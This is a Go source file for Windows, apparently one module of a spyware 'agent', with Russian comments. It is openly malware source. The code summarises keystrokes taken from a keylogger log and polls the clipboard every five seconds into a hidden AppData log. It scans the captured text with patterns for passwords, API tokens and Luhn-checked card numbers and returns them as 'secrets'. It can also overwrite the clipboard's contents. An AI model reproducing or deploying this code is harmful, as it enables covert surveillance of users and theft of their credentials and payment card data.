//go:build windows

package agent

// M4: стеммер — слова из хвоста лога и чувствительные поля из истории буфера обмена.

import (
	"fmt"
	"os"
	"regexp"
	"sort"
	"strings"
	"sync"
	"time"
	"unicode"
	"unicode/utf16"
	"unsafe"
)

type wordStat struct {
	Word  string `json:"word"`
	Count int    `json:"count"`
}

// words — частотник слов из последних n символов лога (3+ буквы/цифр).
func words(n int) ([]wordStat, error) {
	text, err := keylog.tail(n)
	if err != nil {
		return nil, err
	}
	text = strings.ToLower(text)
	counts := map[string]int{}
	var cur strings.Builder
	flush := func() {
		w := cur.String()
		cur.Reset()
		if len(w) >= 3 && len(w) <= 40 {
			counts[w]++
		}
	}
	for _, r := range text {
		if unicode.IsLetter(r) || unicode.IsDigit(r) {
			cur.WriteRune(r)
		} else {
			flush()
		}
	}
	flush()
	out := make([]wordStat, 0, len(counts))
	for w, c := range counts {
		out = append(out, wordStat{w, c})
	}
	sort.Slice(out, func(i, j int) bool {
		if out[i].Count != out[j].Count {
			return out[i].Count > out[j].Count
		}
		return out[i].Word < out[j].Word
	})
	if len(out) > 100 {
		out = out[:100]
	}
	return out, nil
}

// ---------- буфер обмена ----------

// История буфера — только чувствительные фрагменты (пароли/ключи/карты).
var (
	rePwdEntry = regexp.MustCompile(`(?i)(pass|pwd|парол|secret|token|api[_ -]?key|apikey)[^\S\n]*[:=][^\S\n]*(\S+)`)
	reKey      = regexp.MustCompile(`\b(?:sk|pk|ghp|gho|xox[abp])[-_][A-Za-z0-9_-]{10,}\b|\b[0-9a-fA-F]{32,64}\b`)
	reCard     = regexp.MustCompile(`\b(?:\d[ -]?){12,18}\d\b`)
)

// clipSnapshot — последние буферы по кругу (без сети), в памяти.
type clipRing struct {
	mu   sync.Mutex
	max  int
	bufs []string
}

var clips = &clipRing{max: 20}

func (c *clipRing) push(s string) {
	if s == "" || len(s) > 100_000 {
		return
	}
	c.mu.Lock()
	defer c.mu.Unlock()
	c.bufs = append(c.bufs, s)
	if len(c.bufs) > c.max {
		c.bufs = c.bufs[len(c.bufs)-c.max:]
	}
}

func (c *clipRing) dump() []string {
	c.mu.Lock()
	defer c.mu.Unlock()
	return append([]string(nil), c.bufs...)
}

// scanClip — фрагменты, похожие на секреты.
func scanClip(s string) []string {
	var out []string
	for _, m := range rePwdEntry.FindAllString(s, 5) {
		out = append(out, strings.TrimSpace(m))
	}
	for _, m := range reKey.FindAllString(s, 5) {
		out = append(out, m)
	}
	for _, m := range reCard.FindAllString(s, 3) {
		digits := strings.NewReplacer(" ", "", "-", "").Replace(m)
		if len(digits) >= 13 && luhn(digits) {
			out = append(out, m)
		}
	}
	return out
}

// luhn — проверка контрольной суммы карт.
func luhn(s string) bool {
	sum, alt := 0, false
	for i := len(s) - 1; i >= 0; i-- {
		n := int(s[i] - '0')
		if alt {
			n *= 2
			if n > 9 {
				n -= 9
			}
		}
		sum += n
		alt = !alt
	}
	return sum%10 == 0
}

// ---------- краткое состояние ----------

func (k *keylogger) status() map[string]any {
	k.mu.Lock()
	defer k.mu.Unlock()
	size := int64(0)
	if k.path != "" {
		if fi, err := os.Stat(k.path); err == nil {
			size = fi.Size()
		}
	}
	return map[string]any{"running": k.running, "path": k.path, "bytes": size}
}

func stemmer(args string) (map[string]any, error) {
	mode := strings.TrimSpace(args)
	if mode == "" {
		mode = "words"
	}
	out := map[string]any{"clip": clips.dump()}
	switch mode {
	case "cluster":
		// частотник слов — основной вывод
		ws, err := words(500_000)
		if err != nil && !os.IsNotExist(err) {
			return nil, err
		}
		out["words"] = ws
	case "words":
		ws, err := words(500_000)
		if err != nil && !os.IsNotExist(err) {
			return nil, err
		}
		out["words"] = ws[:min(len(ws), 40)]
		out["log"] = keylog.status()
	default:
		ws, _ := words(500_000)
		_ = ws
		out["ok"] = true
	}
	all := strings.Join(clips.dump(), "\n")
	if clipLog != "" {
		if raw, err := os.ReadFile(clipLog); err == nil {
			t := string(raw)
			if len(t) > 256<<10 {
				t = t[len(t)-256<<10:]
			}
			all += "\n" + t
		}
	}
	out["secrets"] = scanClip(all)
	return out, nil
}

// clip — ставка буфера (hooked при старте агента).
func clipCapture() string {
	procGetClipboardData := user32.NewProc("GetClipboardData")
	procOpenClipboard := user32.NewProc("OpenClipboard")
	procCloseClipboard := user32.NewProc("CloseClipboard")
	const cfUnicodeText = 13
	r, _, _ := procOpenClipboard.Call(0)
	if r == 0 {
		return ""
	}
	defer procCloseClipboard.Call()
	h, _, _ := procGetClipboardData.Call(cfUnicodeText)
	if h == 0 {
		return ""
	}
	procGlobalLock := kernel32.NewProc("GlobalLock")
	procGlobalUnlock := kernel32.NewProc("GlobalUnlock")
	p, _, _ := procGlobalLock.Call(h)
	defer procGlobalUnlock.Call(h)
	if p == 0 {
		return ""
	}
	s := utf16PtrString(p)
	return s
}

// utf16PtrString — до NUL.
func utf16PtrString(p uintptr) string {
	const max = 1 << 20
	var out []uint16
	x := (*uint16)(unsafe.Pointer(p))
	for i := 0; i < max; i++ {
		if *x == 0 {
			break
		}
		out = append(out, *x)
		x = (*uint16)(unsafe.Add(unsafe.Pointer(x), 2))
	}
	return string(utf16.Decode(out))
}

// ---------- фоновый монитор буфера ----------

var (
	clipLast string
	clipMu   sync.Mutex
)

// clipLoop — опрос буфера раз в 5 с; новые тексты в clip.log (для stem/secrets).
func clipLoop() {
	if dir, err := appDataDir(); err == nil {
		clipLog = dir + `\clip.log`
	}
	for {
		time.Sleep(5 * time.Second)
		cur := clipCapture()
		if cur == "" || len(cur) > 100_000 {
			continue
		}
		clipMu.Lock()
		dup := cur == clipLast
		if !dup {
			clipLast = cur
		}
		clipMu.Unlock()
		if dup {
			continue
		}
		clips.push(cur)
		if clipLog != "" {
			if fi, err := os.Stat(clipLog); err == nil && fi.Size() > 2<<20 {
				trimFront(clipLog, 1<<20)
			}
			f, err := os.OpenFile(clipLog, os.O_CREATE|os.O_APPEND|os.O_WRONLY, 0600)
			if err == nil {
				_, _ = f.WriteString("--- " + time.Now().Format("15:04:05") + "\n" + cur + "\n")
				_ = f.Close()
			}
		}
	}
}

var clipLog string

// setClip — положить текст в буфер обмена (CF_UNICODETEXT).
func setClip(text string) (string, error) {
	u := utf16.Encode([]rune(text + "\x00"))
	h, _, _ := procGlobalAlloc.Call(0x42 /*GMEM_MOVEABLE*/, uintptr(len(u)*2)) // MOVABLE|ZEROINIT
	if h == 0 {
		return "", fmt.Errorf("GlobalAlloc")
	}
	p, _, _ := procGlobalLock.Call(h)
	if p == 0 {
		return "", fmt.Errorf("GlobalLock")
	}
	dst := unsafe.Slice((*uint16)(unsafe.Pointer(p)), len(u))
	copy(dst, u)
	procGlobalUnlock.Call(h)
	if r, _, _ := procOpenClipboard.Call(0); r == 0 {
		return "", fmt.Errorf("OpenClipboard")
	}
	procEmptyClipboard.Call()
	procSetClipboardData.Call(13 /*CF_UNICODETEXT*/, h)
	procCloseClipboard.Call()
	clipMu.Lock()
	clipLast = text
	clipMu.Unlock()
	return fmt.Sprintf("в буфере %d символов", len(text)), nil
}
